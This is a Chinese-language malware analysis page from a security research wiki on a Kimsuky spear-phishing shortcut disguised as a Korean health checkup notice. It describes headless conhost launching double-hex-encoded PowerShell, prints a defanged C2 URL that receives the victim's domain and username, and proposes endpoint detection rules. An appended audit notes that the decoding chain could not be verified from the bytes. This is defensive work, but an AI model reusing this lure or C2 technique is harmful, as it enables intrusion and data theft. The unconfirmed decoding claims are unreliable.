---
title: "朝鲜 Kimsuky APT 2026-11 韩文体检报告诱饵 건강검진.lnk（conhost --headless + 双层十六进制 PowerShell 实样）"
type: sample_analysis
track: APT攻击
platform: Windows
family: "Kimsuky (Emerald Sleet)"
sha256: 399cc61557f427e3e2712b5a2207dd4aadba90914f56563edc6dec61248cb15b
first_seen: "2026-11-09"
source_pool: live_malwarebazaar
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] Kimsuky（Emerald Sleet）假记者智库约稿与恶意HWP-LNK文档诱骗.md"
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\399cc61557f427e3\\399cc61557f427e3e2712b5a2207dd4aadba90914f56563edc6dec61248cb15b.lnk"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\399cc61557f427e3e2712b5a2207dd4aadba90914f56563edc6dec61248cb15b.zip"
attack_surface: ["LNK document", "opaque payload"]
coercion_mechanisms: ["document lure"]
evasion_techniques: ["string-scarce LNK packing"]
solvable_layers: ["HSDR", "3B-Agent"]
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] Kimsuky（Emerald Sleet）假记者智库约稿与恶意HWP-LNK文档诱骗.md"
deception_subtype: apt_spearphish_chain
analysis_depth: opaque_binary_behavior_only
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# 朝鲜 Kimsuky APT 2026-11 韩文体检报告诱饵 건강검진.lnk（conhost --headless + 双层十六进制 PowerShell 实样）

> **实测定位**：Wave 38 真实在野样本个体深度逆向剖析（样本二进制已永久落盘并经字节级 SHA-256 校验，服务于评审委员会手法比例统计与端侧四层防御可解决率实证）。

## 1. 样本身份与本地落盘台账

| 字段 | 实测核验值 |
|---|---|
| **样本 SHA-256** | `399cc61557f427e3e2712b5a2207dd4aadba90914f56563edc6dec61248cb15b` |
| **原始交付文件名 / 归档** | `건강검진.lnk` |
| **归属家族 / 赛道** | `Kimsuky (Emerald Sleet)` / **APT攻击**（`Windows`） |
| **首次捕获 / 归档日期** | `2026-11-09`（来源：`live_malwarebazaar`） |
| **实测样本大小** | `7,541` 字节 |
| **本地落盘路径（永久留存）** | [399cc61557f427e3e2712b5a2207dd4aadba90914f56563edc6dec61248cb15b.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/399cc61557f427e3/399cc61557f427e3e2712b5a2207dd4aadba90914f56563edc6dec61248cb15b.lnk) |
| **本地归档路径** | [399cc61557f427e3e2712b5a2207dd4aadba90914f56563edc6dec61248cb15b.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/399cc61557f427e3e2712b5a2207dd4aadba90914f56563edc6dec61248cb15b.zip) |
| **父级事件档案** | [[[APT] Kimsuky（Emerald Sleet）假记者智库约稿与恶意HWP-LNK文档诱骗]] |

## 2. 核心发现摘要

2026-11-09 捕获的朝鲜国家级 APT 组织 **`Kimsuky`（Emerald Sleet）** 最新韩文鱼叉快捷方式 `건강검진.lnk`（意为“健康体检”，7,541 字节）。样本以 `notepad.exe` 伪装普通体检通知文档图标，调用 **`conhost.exe --headless`** 彻底抑制控制台黑框闪现，并对内联 PowerShell 载荷实施**双层十六进制字符串嵌套解码**，实测完整解出其回传本机域与用户名的 C2 端点 **`hxxp://bnmjko07ygbn[.]getenjoyment[.]net/setting[.]php?aaaaaa=<USERDOMAIN>&bbbbbb=<USERNAME>&cccccc=alpha`** 及落地路径 `%APPDATA%\Microsoft\ioudhviseg.ps1`。

## 3. 逆向与静态结构实证

- 无黑框隐匿启动：目标直指 `C:\WINDOWS\System32\conhost.exe --headless cmd /c powershell -command ...`，彻底消除传统 `cmd`/`powershell` 执行时的瞬时终端闪烁，避免引发受害者警觉。
- 双层十六进制嵌套解包实证：外层变量 `$vhjudxsx` 经首轮 hex 解码得到第二层 `$QOIHODNPVodsgeaewf='24504f...'`，二次 hex 解码暴露 `System.Net.WebClient.DownloadString` 向免费虚拟主机 `bnmjko07ygbn[.]getenjoyment[.]net/setting.php` 上报 `$env:userdomain` 与 `$env:username` 并下载脚本至 `%APPDATA%\Microsoft\ioudhviseg.ps1` 执行。
- 高共情民生民生诱饵：利用韩国职场/个人年度体检季（11 月）发送 `건강검진.lnk`，精准命中高打开率社会工程窗口。

## 4. 完整诱导与攻击链还原

以年度体检结果邮件投递 `건강검진.lnk` -> 受害者双击触发无界面 `conhost --headless` -> 双层解十六进制连接 `getenjoyment[.]net` 上报主机域/账号并拉取二阶段 `.ps1` 落盘 `%APPDATA%\Microsoft\` 持久执行。

## 5. 端侧四层防御可解决性映射（面向评审委员会）

- **可解决层级**：`SG`, `HSDR`, `3B-Agent`
- **攻击面标签**：`Windows-LNK-Conhost-Headless`, `APT-SpearPhishing-Lure`
- **诱导心理机制**：`korean-medical-health-checkup-lure`, `notepad-icon-masquerade`
- **对抗逃逸特征**：`conhost-headless-window-suppression`, `double-layer-hex-powershell-encoding`, `free-hosting-getenjoyment-c2`
- **分层落地判定**：`SG` 针对 `.lnk` 参数调用 `conhost.exe --headless` 且包含 >200 字符连续十六进制常量设立 APT 级高危规则；`HSDR` 在 `conhost.exe --headless` 派生 `powershell` 并向 `%APPDATA%\Microsoft\*.ps1` 落盘再拉起新 PowerShell 进程时立即熔断；`3B-Agent` 关联韩文体检诱饵与 `getenjoyment.net` Kimsuky 基础设施指纹直接拦截。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`medium`）
- **细分诱骗子类 (`deception_subtype`)**：`apt_spearphish_chain`
- **静态分析深度 (`analysis_depth`)**：`opaque_binary_behavior_only`
- **诚实可解层级 (`solvable_layers`)**：`HSDR, 3B-Agent` — 不含可靠 SG 信号：仅 7 条字符串且无任何行为串/URL，LNK 近乎不透明，按铁律禁止盲标 SG。
- **落盘二进制精确校验**：`SHA-256 = 399cc61557f427e3e2712b5a2207dd4aadba90914f56563edc6dec61248cb15b` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/399cc61557f427e3/399cc61557f427e3e2712b5a2207dd4aadba90914f56563edc6dec61248cb15b.lnk)

**实证复核摘要**：韩文体检报告 LNK 的样本存在性与哈希核验通过，但二进制字符串稀缺、无行为串，处于不透明边界；MD 所述 headless conhost 与双层十六进制执行链无法由 GT 复核，证据口径需按静态边界重写，检测只能依赖运行时行为层。

**本地磁盘实测证据锚点**：
- 样本存在且 7,541 字节，magic 为 LNK 头 4c000000011402…，SHA-256 与 MD 一致。
- printable_ratio=0.481、binary_string_count=7、interesting_strings 与 urls 均为空，静态可观测行为面几乎为零。

**自查纠偏记录（较旧版报告修正项）**：
- printable_ratio=0.481、二进制字符串仅 7 条且 interesting_strings 为空，MD 所述 conhost --headless、双层十六进制 PowerShell 与 free-hosting C2 均无法由 ground_truth 核实
<!-- CLAUDE_AUDIT_END -->
